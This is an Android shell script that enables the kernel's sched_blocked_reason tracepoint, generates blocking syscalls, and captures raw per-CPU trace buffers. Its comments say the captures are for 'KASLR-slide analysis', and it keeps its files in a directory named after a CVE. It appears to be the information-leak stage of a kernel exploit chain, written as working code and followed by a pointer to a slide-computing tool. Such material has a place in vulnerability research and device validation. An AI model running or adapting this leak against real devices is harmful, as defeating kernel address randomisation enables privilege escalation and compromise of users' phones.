#!/system/bin/sh
# Capture sched_blocked_reason events for KASLR-slide analysis.
#
# Usage:
#   grab-slide.sh [outdir]          # default /data/local/tmp/cve99235/slide
#
# Env:
#   TR=/sys/kernel/tracing          # tracefs mount
#   COUNT=200                       # blocking-syscall iterations
#   FORKER=/data/local/tmp/forker   # optional: forker <threads> <loops>
#
# Output:
#   bl_<cpu>.bin       raw trace_pipe_raw captures
#   bl_text.txt        text trace
#   bl_text_sched.txt  only sched_blocked_reason lines
#
# The script saves and restores tracing_on and the event enable state. It
# clears the text trace buffer before capturing, and requires write access
# to tracefs (shell domain on the validated device).
set -u

TR=${TR:-/sys/kernel/tracing}
OUT=${1:-/data/local/tmp/cve99235/slide}
COUNT=${COUNT:-200}

for f in "$TR/tracing_on" \
         "$TR/events/sched/sched_blocked_reason/enable" \
         "$TR/per_cpu/cpu0/trace_pipe_raw" \
         "$TR/trace"; do
    if [ ! -e "$f" ]; then
        echo "missing $f (tracefs not mounted, no permission, or wrong kernel)" >&2
        exit 2
    fi
done

mkdir -p "$OUT" || exit 1
rm -f "$OUT"/bl_*.bin "$OUT"/bl_text.txt "$OUT"/bl_text_sched.txt

saved_on=$(cat "$TR/tracing_on" 2>/dev/null)
saved_ev=$(cat "$TR/events/sched/sched_blocked_reason/enable" 2>/dev/null)

echo 0 > "$TR/tracing_on" || exit 3
: > "$TR/trace" 2>/dev/null
echo 1 > "$TR/events/sched/sched_blocked_reason/enable" || exit 3
echo 1 > "$TR/tracing_on" || exit 3

pids=""
for c in 0 1 2 3 4 5 6 7; do
    [ -e "$TR/per_cpu/cpu$c/trace_pipe_raw" ] || continue
    cat "$TR/per_cpu/cpu$c/trace_pipe_raw" > "$OUT/bl_$c.bin" 2>/dev/null &
    pids="$pids $!"
done

i=0
while [ "$i" -lt "$COUNT" ]; do
    if [ -n "${FORKER:-}" ] && [ -x "${FORKER:-}" ]; then
        "$FORKER" 4 10 >/dev/null 2>&1
    else
        ( sleep 0.02 ) &
    fi
    i=$((i + 1))
done

sleep 1

echo 0 > "$TR/tracing_on"
for p in $pids; do
    kill "$p" 2>/dev/null
done
sleep 1

cat "$TR/trace" > "$OUT/bl_text.txt" 2>/dev/null
grep 'sched_blocked_reason' "$TR/trace" > "$OUT/bl_text_sched.txt" 2>/dev/null

[ -n "${saved_ev:-}" ] && echo "$saved_ev" > "$TR/events/sched/sched_blocked_reason/enable"
[ -n "${saved_on:-}" ] && echo "$saved_on" > "$TR/tracing_on"

ls -l "$OUT"
echo "next: python3 tools/slide_from_bins.py $OUT"
